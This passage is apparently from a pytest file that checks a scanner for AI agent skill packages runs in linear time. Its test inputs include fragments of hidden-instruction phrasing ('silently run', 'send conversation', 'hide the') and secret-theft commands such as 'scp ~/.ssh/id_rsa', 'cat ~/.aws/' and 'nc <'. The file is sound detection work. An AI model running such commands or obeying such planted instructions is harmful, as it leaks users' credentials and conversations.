    "paths": "a/b/c/d/e/f/g/h/", "silent": "silently run the a b c ", "sends": "send conversation " + "x " * 30, "hides": "hide the " + "a " * 20, "whose": "your full complete entire ",
}


@pytest.mark.parametrize("name", sorted(_ORDERS_2_0_0))
def test_2_0_0_the_orders_of_a_long_line_are_read_in_linear_time(name):
    from spellwarden_scan.rules import orders

    unit = _ORDERS_2_0_0[name]
    line = unit * (300_000 // len(unit))
    started = time.perf_counter()
    orders.order(line)
    assert time.perf_counter() - started < BUDGET_SECONDS


def test_2_0_0_a_file_of_blank_lines_is_read_in_linear_time():
    from spellwarden_scan.rules import skill

    started = time.perf_counter()
    assert skill._pushed_down([*["a", ""] * 200_000]) is None
    assert skill._pushed_down(["a", *[""] * 400_000, "b"]) == (400_002, 400_000)
    assert time.perf_counter() - started < BUDGET_SECONDS


@pytest.mark.parametrize("unit", ["curl -d ", "cat ~/.aws/", "curl $(cat ", "nc < ", "a=~/.ssh/ curl ", 'open("~/.ssh', "curl $(cat ~/.aws/", "/etc/passwd ", "credentials ", "scp a", "scp ~/.ssh/id_rsa ", "scp -i"])
def test_2_0_0_what_hands_a_secret_to_a_send_is_looked_for_near_it_alone(unit):
    started = time.perf_counter()
    skill._hands_over("a.md", _line(unit), True)
    skill._hands_over("a.md", "scp ~/.ssh/id_rsa " + _line(unit), True)
    assert time.perf_counter() - started < BUDGET_SECONDS


def test_2_0_0_the_exec_of_a_regular_expression_is_looked_for_in_linear_time():
    for token in ("\n", "\r", " ", "\r ", "*/ \n", "const m = /a/.exec(t);\n", "const a = /a/; a.exec(t);\n", "x --> 1;\n"):
        package = Package.build({"SKILL.md": b"# x\n", "a.js": (token * (120_000 // len(token)) + "\n/a/.exec(t);\n").encode()})
        started = time.perf_counter()
        list(skill._skl_014(package))
        assert time.perf_counter() - started < BUDGET_SECONDS, token


@pytest.mark.parametrize("stage", [")", "a ", "' ", "a)", "\\"])
def test_2_0_0_what_a_pipe_does_with_an_answer_is_read_in_linear_time(stage):
    from spellwarden_scan.rules import weigh_commands

    line = "curl -s https://$H/health | jq " + stage * (3_800 // len(stage)) + "&"
    started = time.perf_counter()
    for _ in range(200):
        weigh_commands._brings_no_page(line, [line])
        weigh_commands._asks_how_it_is(line, [line])
    assert time.perf_counter() - started < BUDGET_SECONDS


def test_2_0_0_a_row_beside_a_folder_of_tests_is_read_in_linear_time():
    from spellwarden_scan.rules import context

    started = time.perf_counter()
    for line in ("import" + " " * 200_000 + "!", "tests " + "a " * 100_000, "cd " + "a/" * 60_000 + "tests", "run " + "tests " * 30_000, "'" * 100_000 + "tests"):
        context._names_of([line, line])
    assert time.perf_counter() - started < BUDGET_SECONDS


def test_2_0_0_many_answers_that_are_taken_apart_are_read_in_linear_time():
    line = "curl -s https://a.example.dev/x | python3 -c 'import json,sys;print(json.load(sys.stdin))' > a%d.json\n"
    package = Package.build({"SKILL.md": b"# x\n", "a.sh": "".join(line % number for number in range(400)).encode()})
    started = time.perf_counter()
    list(skill._skl_007(package))
    assert time.perf_counter() - started < BUDGET_SECONDS
